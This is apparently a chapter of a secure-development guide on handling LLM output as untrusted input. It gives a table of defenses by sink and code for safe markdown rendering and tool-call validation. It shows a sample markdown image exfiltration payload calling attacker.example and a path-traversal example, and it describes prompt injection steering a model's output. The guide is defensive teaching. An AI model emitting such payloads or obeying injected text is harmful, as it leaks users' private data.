# 5. Handling LLM output safely

LLM output is user input that has passed through a probabilistic transformer, so every place it flows into is an injection sink. OWASP lists this as LLM10 Improper Output Handling in its [2026 Top 10 for LLM Applications](https://genai.owasp.org/top-10-for-llm-applications-2026/).

## Why output is untrusted

1. **Attackers steer it.** Through prompt injection, text planted in a document can make the model emit SQL, HTML or commands that your code then trusts.
2. **The model invents things:** parameters, paths, URLs and package names. "Slopsquatting" attackers register package names that LLMs commonly hallucinate.
3. **Valid format is not valid content.** A well-formed UUID can belong to another tenant, and an amount can be negative.

## Defenses by sink

Encode or validate for the specific sink, at the point of use, exactly as with web input.

| Where output goes | Attack | Defense |
| --- | --- | --- |
| Browser (HTML, markdown) | XSS, image exfiltration, phishing links | Render as text or safe markdown with raw HTML off; allowlist image hosts; strict CSP |
| SQL | SQL injection, text-to-SQL abuse | Parameterized queries; read-only role, row-level security, timeouts, statement allowlist |
| Shell, `eval`, code execution | Remote code execution | No `shell=True` or `eval`; generated code runs only in a sandbox with no network |
| File paths | Path traversal | Resolve the path and confirm it stays inside an allowed root |
| URLs the server fetches | SSRF to metadata or internal services | Domain allowlist, block private IPs after DNS resolution, no redirects |
| Tool-call arguments | Excessive agency, IDOR | Schema validation, then authorization against the session user, then approval |
| Another LLM or agent | Chained injection | Treat it as untrusted input to the next stage |
| Emails, templates, logs | Header, template and log injection | Context-specific encoding; never use output as a template |
| People | Misinformation, social engineering | Citations, an AI-generated label, the real link domain shown |

## Markdown image exfiltration

This attack needs no click. Injected instructions make the model write `![loading](https://attacker.example/log?d=<base64 of private data>)`. The chat UI renders it, the browser fetches the image, and the data is gone. Variants use links, auto-unfurling in Slack or Teams, and 1×1 images.

```tsx
import ReactMarkdown from "react-markdown";

const ALLOWED_IMG_HOSTS = new Set(["cdn.yourapp.com"]);

function safeUrl(url: string): string | null {
  try {
    const u = new URL(url, window.location.origin);
    return ["https:", "http:", "mailto:"].includes(u.protocol) ? u.href : null; // kills javascript:, data:
  } catch { return null; }
}

export function AssistantMessage({ text }: { text: string }) {
  return (
    <ReactMarkdown
      // react-markdown does not render raw HTML unless you add rehype-raw; don't add it
      urlTransform={(url) => safeUrl(url) ?? ""}
      components={{
        img: ({ src }) => {
          const u = src ? safeUrl(src) : null;
          if (!u || !ALLOWED_IMG_HOSTS.has(new URL(u).host)) {
            return <span className="blocked-img">[image blocked]</span>;
          }
          return <img src={u} alt="" referrerPolicy="no-referrer" />;
        },
        a: ({ href, children }) => {
          const u = href ? safeUrl(href) : null;
          if (!u) return <>{children}</>;
          const host = new URL(u).host;
          return (
            <a href={u} target="_blank" rel="noopener noreferrer nofollow">
              {children} <small>({host})</small>{/* show the real destination */}
            </a>
          );
        },
      }}
    >
      {text}
    </ReactMarkdown>
  );
}
```

Add a CSP backstop so a renderer bug still can't leak data: `img-src 'self' cdn.yourapp.com; connect-src 'self'; script-src 'self'`. Apply the same allowlisting server-side before posting to Slack or email, whose renderers you don't control.

## Validating tool calls

Check each call in three layers: shape, then semantics, then authorization.

```python
from pathlib import Path
from pydantic import BaseModel, Field, field_validator
from decimal import Decimal

DOCS_ROOT = Path("/srv/app/docs").resolve()

class RefundArgs(BaseModel):
    order_id: str = Field(pattern=r"^ORD-\d{6}$")
    amount: Decimal = Field(gt=0, le=500)            # a semantic bound, not just "a number"

class ReadDocArgs(BaseModel):
    path: str

    @field_validator("path")
    @classmethod
    def inside_root(cls, v: str) -> str:
        p = (DOCS_ROOT / v).resolve()
        if not p.is_relative_to(DOCS_ROOT):          # blocks ../../etc/passwd and symlink escapes
            raise ValueError("path outside allowed root")
        return str(p)

def execute_refund(raw_args: dict, session_user) -> dict:
    args = RefundArgs.model_validate(raw_args)       # 1. shape + semantics
    order = db.get_order(args.order_id)
    if not order or order.owner_id != session_user.id:   # 2. authorization from the session
        return {"error": "not found"}                # don't reveal that it exists
    if args.amount > order.refundable:               # order total minus earlier refunds
        return {"error": "amount exceeds what is left to refund"}
    return queue_for_human_approval(order, args.amount)  # 3. irreversible, so a human decides
```

Errors go back to the model as `tool_result` content so it can recover. Keep them short and free of internal details.

## More controls

- **Canary tokens:** put a random unique string in the system prompt and alert if it appears in any output. Scan outputs for secret patterns before they leave your backend.
- **Streaming:** sanitize at render time on every re-render, or unsafe chunks show before the final check runs.
- **Generated code and dependencies:** review before running, and confirm suggested packages exist and have real history.
- **Text-to-SQL:** database row-level security, so the model's SQL physically cannot see other tenants' rows.
- **Logging:** record what the model emitted and what you executed, separately.

The rule behind all of this: every authority decision lives in your code, never in the model. The model proposes; your code decides.
